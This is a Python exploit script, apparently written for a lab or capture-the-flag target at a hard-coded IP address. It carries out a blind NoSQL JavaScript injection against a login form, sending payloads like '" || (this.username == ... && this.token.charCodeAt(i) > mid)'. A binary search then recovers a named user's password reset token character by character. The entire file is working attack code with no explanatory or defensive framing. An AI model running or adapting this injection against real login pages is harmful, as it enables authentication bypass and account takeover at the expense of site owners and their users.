# !/usr/bin/env python3
import requests
from urllib.parse import quote_plus

def oracle(query):
    r = requests.post(
        'http://154.57.164.66:43183/login',
        headers = {'Content-Type': 'application/x-www-form-urlencoded'},
        data = f'username={quote_plus(query)}&password=doesNotMatterIamBypassed'
    )

    return 'credentials.' in r.text

passwordResetToken = ''
for i in range(24):
    low = 45  # '-'
    high = 90 # 'Z'
    while low <= high:
        mid = (high + low) // 2
        if oracle(f'" || (this.username == "bmdyy" && this.token.charCodeAt({i}) > {mid}) || "" != "'):
            low = mid + 1
        elif oracle(f'" || (this.username == "bmdyy" && this.token.charCodeAt({i}) < {mid}) || "" != "'):
            high = mid - 1
        else:
            passwordResetToken += chr(mid)
            print(passwordResetToken)
            break
